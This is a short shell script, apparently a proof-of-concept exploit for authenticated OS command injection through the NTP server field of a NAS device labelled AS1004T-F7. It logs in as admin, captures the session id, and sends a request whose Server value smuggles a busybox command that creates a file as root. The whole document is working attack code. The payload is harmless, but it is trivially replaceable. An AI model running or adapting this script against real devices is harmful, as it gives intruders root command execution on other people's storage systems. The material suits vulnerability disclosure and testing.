#!/bin/sh
# AS1004T-F7 -- authenticated OS command injection via the NTP server field.
# Usage: poc.sh <host:port> <admin-password>
# The device answers error_code 5010 both for the benign and the injected value;
# the proof is the file /tmp/ab_pwn created on the NAS by the injected command.
set -u
HOST="${1:?usage: poc.sh <host:port> <admin-password>}"
PW="${2:?usage: poc.sh <host:port> <admin-password>}"
BASE="http://$HOST"

echo "[1] login as admin"
LOGIN=$(curl -s "$BASE/portal/apis/login.cgi?act=login&account=admin&password=$PW")
echo "    $LOGIN"
SID=$(printf '%s' "$LOGIN" | sed -n 's/.*"sid"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p')
if [ -z "$SID" ]; then
  echo "[-] no sid returned; adjust credentials"
  exit 1
fi
echo "    sid=$SID"

echo "[2] benign control: Server=127.0.0.1"
curl -s "$BASE/portal/apis/settings/regional.cgi?sid=$SID&act=set&tab=Time&IsEnabled=Yes&Interval=daily&Server=127.0.0.1"
echo

echo "[3] injection: Server=127.0.0.1;/bin/busybox touch /tmp/ab_pwn;"
curl -s "$BASE/portal/apis/settings/regional.cgi?sid=$SID&act=set&tab=Time&IsEnabled=Yes&Interval=daily&Server=127.0.0.1%3B%2Fbin%2Fbusybox%20touch%20%2Ftmp%2Fab_pwn%3B"
echo

echo "[4] expected: error_code 5010 in both cases; /tmp/ab_pwn now exists on the device (root)"
